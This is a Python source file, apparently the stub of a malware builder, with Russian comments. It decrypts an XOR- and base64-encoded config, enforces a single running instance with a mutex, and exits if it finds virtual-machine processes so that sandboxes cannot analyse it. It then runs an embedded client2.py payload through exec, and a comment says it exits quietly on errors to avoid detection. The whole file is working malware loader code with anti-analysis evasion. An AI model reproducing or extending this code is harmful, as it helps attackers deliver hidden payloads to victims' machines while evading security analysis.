# stub.py
import sys, os, ctypes, subprocess, base64, json, time

# --- CONFIG DECRYPTION ---
CFG_B64 = "CFG_B64"
CFG_KEY = "CFG_KEY"

def get_config():
    try:
        decoded = base64.b64decode(CFG_B64.encode()).decode()
        result = "".join(chr(ord(ch) ^ ord(CFG_KEY[i % len(CFG_KEY)])) for i, ch in enumerate(decoded))
        return json.loads(result)
    except Exception:
        return {}

cfg = get_config()

# --- MUTEX CHECK ---
# Если мутекс уже существует (клиент уже запущен), выходим
def check_mutex():
    try:
        mutex_name = cfg.get("mutex", "KARAR_DEFAULT_MUTEX")
        # Создаем мутекс
        mutex = ctypes.windll.kernel32.CreateMutexW(None, False, mutex_name)
        last_error = ctypes.windll.kernel32.GetLastError()
        if last_error == 183: # ERROR_ALREADY_EXISTS
            sys.exit(0)
    except Exception:
        pass

# --- ANTI-VPS CHECK ---
# Если пользователь поставил галочку Anti-VPS, ищем процессы виртуалок
def check_anti_vps():
    if not cfg.get("antivps", False):
        return
    
    vps_procs = ["vmtoolsd.exe", "vboxservice.exe", "vmsrvc.exe", "qemu-ga.exe", "vboxuser.exe"]
    try:
        flags = getattr(subprocess, "CREATE_NO_WINDOW", 0x08000000)
        output = subprocess.check_output("tasklist", shell=True, creationflags=flags).decode('cp866', errors='ignore').lower()
        for proc in vps_procs:
            if proc in output:
                sys.exit(0) # Выходим, если нашли виртуалку
    except Exception:
        pass

# --- RUN PAYLOAD ---
# Запускаем основной скрипт (client2.py), который запакован внутрь exe
def run_payload():
    try:
        # Ищем client2.py в папке с распакованными файлами PyInstaller (sys._MEIPASS)
        if getattr(sys, 'frozen', False):
            base_path = sys._MEIPASS
        else:
            base_path = os.path.dirname(os.path.abspath(__file__))
            
        payload_path = os.path.join(base_path, "client2.py")
        
        if os.path.exists(payload_path):
            with open(payload_path, "r", encoding="utf-8") as f:
                code = f.read()
            # Запускаем код из client2.py
            exec(code, {"__name__": "__main__", "__file__": payload_path})
        else:
            sys.exit(0)
    except Exception:
        # В случае ошибки просто выходим (чтобы не спалиться)
        sys.exit(0)

if __name__ == "__main__":
    check_mutex()
    check_anti_vps()
    run_payload()